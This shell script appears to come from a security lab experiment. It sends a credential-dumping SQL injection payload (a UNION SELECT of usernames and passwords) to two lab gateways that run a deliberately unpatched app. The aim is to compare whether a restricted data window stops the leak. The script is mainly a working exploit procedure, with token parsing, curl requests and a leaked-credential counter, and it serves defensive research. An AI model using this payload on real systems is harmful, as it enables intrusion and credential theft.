#!/bin/sh
# M-ISO controlled contrast, run from inside the attacker container.
# Reuses the EXACT Phase D procedure + UNION payload from attack/m3_experiment.sh /
# attack/red-team.md. No new payloads are invented.
#
#   Usage: miso_contrast.sh <BASE_URL> <LABEL>
#     BASE_URL e.g. http://gateway_v2b_sp:8080   (host :8092, full-table DB handle)
#              e.g. http://gateway_v2b_iso:8080  (host :8093, broker projection window)
#
# The app image is byte-identical on both targets (target/variants/v2-buggy, raw-concat
# `WHERE id='$uid'` sink, UNPATCHED). The ONLY difference is the data window behind it.
# Scope: only lab gateways by service name. No internet (noegress network).
set -u
BASE="$1"
LABEL="$2"
W=/tmp/miso_$$

# The one credential-dumping UNION payload from Phase D (m3_experiment.sh line 76/89),
# unchanged: id = 1' UNION ALL SELECT username,password FROM users-- -
PAYLOAD="1' UNION ALL SELECT username,password FROM users-- -"

mkdir -p "$W"

# parse_tokens <htmlfile> -> prints "TOK_PAGE TOK_LOOKUP TOK_ID TOK_GUEST"
parse_tokens() {
  python3 -I - "$1" <<'PY'
import re,sys
html=open(sys.argv[1]).read()
m=re.search(r"\?(s_[0-9a-f]+)=(s_[0-9a-f]+)&(s_[0-9a-f]+)=1", html)
g=re.search(r"\?s_[0-9a-f]+=(s_[0-9a-f]+)'>s_", html)
page,lookup,idt=m.group(1),m.group(2),m.group(3)
guest=g.group(1) if g else "NA"
print(page,lookup,idt,guest)
PY
}

# count_creds <bodyfile> -> prints count of credential VALUE tokens present
count_creds() {
  python3 -I - "$1" <<'PY'
import sys
body=open(sys.argv[1],encoding="utf-8",errors="replace").read()
# The exact seeded credential values (users table): admin/admin, gordonb/abc123,
# smithy/password. Count occurrences of each as a crude exfiltration meter.
markers=["gordonb","abc123","smithy","admin","password"]
total=sum(body.count(m) for m in markers)
print(total)
PY
}

echo "################ M-ISO CONTRAST : $LABEL ($BASE) ################"
echo "[*] app image: target/variants/v2-buggy (UNPATCHED raw-concat SQLi sink) - IDENTICAL on :8092 and :8093"
echo "[*] Phase D UNION payload (verbatim from m3_experiment.sh): id=$PAYLOAD"
echo

echo "---- STEP 1: map a fresh session (load home, parse per-session tokens) ----"
rm -f "$W/jar.txt"
curl -s -c "$W/jar.txt" "$BASE/index.php" > "$W/home.html"
echo "[home HTML]"; cat "$W/home.html"; echo
set -- $(parse_tokens "$W/home.html")
PAGE=$1; LOOKUP=$2; ID=$3; GUEST=$4
echo "[parsed tokens] page=$PAGE lookup=$LOOKUP id=$ID guestbook=$GUEST"
echo

echo "---- STEP 2: LEGIT lookup id=2 with this session's tokens (expect 'Gordon Brown') ----"
curl -s -b "$W/jar.txt" -G "$BASE/index.php" \
  --data-urlencode "$PAGE=$LOOKUP" --data-urlencode "$ID=2" > "$W/legit.html"
cat "$W/legit.html"; echo
if grep -q "Gordon Brown" "$W/legit.html"; then
  echo "[legit lookup] OK  (public record resolved)"
else
  echo "[legit lookup] FAIL (expected Gordon Brown)"
fi
echo

echo "---- STEP 3: Phase D UNION SQLi through this session's id token ----"
curl -s -b "$W/jar.txt" -G "$BASE/index.php" \
  --data-urlencode "$PAGE=$LOOKUP" \
  --data-urlencode "$ID=$PAYLOAD" > "$W/sqli.html"
echo "[raw response body]"; cat "$W/sqli.html"; echo
echo

CREDS=$(count_creds "$W/sqli.html")
# Injection "executed at the app layer" = the injected SQL reached the DB engine.
# Either it returned injected rows (creds) OR the DB raised a column error for the
# injected UNION (no such column: username) - both prove the sink ran the attacker SQL.
if grep -qiE "no such column|UNION|PDOException|SQLSTATE" "$W/sqli.html" || [ "$CREDS" -gt 0 ]; then
  INJ="YES"
else
  INJ="UNKNOWN (no row dump and no SQL error signature)"
fi

echo "================ RESULT : $LABEL ================"
echo "injection executed at app layer? : $INJ"
echo "credential value tokens in response (admin/gordonb/abc123/smithy/password): $CREDS"
if [ "$CREDS" -gt 0 ]; then
  echo "  -> CREDENTIALS EXFILTRATED (data breach)"
else
  echo "  -> NO credential bytes returned (exploit ran, breach contained by data window)"
fi
echo "legit lookup still correct?        : $(grep -q 'Gordon Brown' "$W/legit.html" && echo YES || echo NO)"
echo "=================================================="
rm -rf "$W"
